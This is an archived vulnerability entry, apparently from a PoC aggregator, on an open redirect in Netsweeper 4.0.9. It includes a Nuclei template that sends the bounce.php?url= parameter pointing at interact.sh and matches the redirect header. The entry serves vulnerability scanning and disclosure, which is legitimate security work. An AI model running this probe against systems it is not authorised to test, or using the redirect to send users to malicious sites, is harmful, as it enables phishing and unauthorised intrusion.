---
title: 'netsweeper-open-redirect: Netsweeper 4.0.9 - Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Netsweeper 4.0.9
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/netsweeper/netsweeper-open-redirect.yaml
biupoc_url: https://poc.biu.life/ti/jbLGNJr7Q2MATjS2Z8wtXmcTiuFJ4i5ERUnyrMprPczvVxvJEiDO2T56Zy1VemdW6bJY2UdtWY42lBJO1Y_DyzDZY_sd
references:
- https://s4e.io/tools/netsweeper-open-redirect
- https://vulners.com/zdt/1337DAY-ID-24027
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/projectdiscovery/nuclei-templates/issues/13698
- https://vulners.com/search/vendors/netsweeper/products/netsweeper
- https://www.greynoise.io/resources/noiseletter-october-2025
---

# netsweeper-open-redirect: Netsweeper 4.0.9 - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jbLGNJr7Q2MATjS2Z8wtXmcTiuFJ4i5ERUnyrMprPczvVxvJEiDO2T56Zy1VemdW6bJY2UdtWY42lBJO1Y_DyzDZY_sd) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Netsweeper 4.0.9
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Netsweeper 4.0.9 contains an open redirect vulnerability. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: netsweeper-open-redirect

info:
  name: Netsweeper 4.0.9 - Open Redirect
  author: daffainfo
  severity: medium
  description: Netsweeper 4.0.9 contains an open redirect vulnerability. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://packetstormsecurity.com/files/download/133034/netsweeper-issues.tgz
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-601
  metadata:
    max-request: 1
  tags: netsweeper,redirect,packetstorm,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/webadmin/authportal/bounce.php?url=https://interact.sh/"

    matchers:
      - type: regex
        part: header
        regex:
          - '(?m)^(?:Location\s*?:\s*?)(?:https?://|//)(?:[a-zA-Z0-9\-_\.@]*)interact\.sh.*$'
# digest: 490a004630440220222a714db2b9cab2aee480aafe4898e79b673b3ab5c27e041119331b4d414dc902202c5d15935c8df76554f0ba89086c7a719a8bfd2fc866aadd3f159dc8fc300968:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_netsweeper-open-redirect-netsweeper-4-0-9-open-redirect.yaml`](../../pocs/2025/2025_netsweeper-open-redirect-netsweeper-4-0-9-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/netsweeper/netsweeper-open-redirect.yaml
- https://s4e.io/tools/netsweeper-open-redirect
- https://vulners.com/zdt/1337DAY-ID-24027
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/projectdiscovery/nuclei-templates/issues/13698
- https://vulners.com/search/vendors/netsweeper/products/netsweeper
- https://www.greynoise.io/resources/noiseletter-october-2025
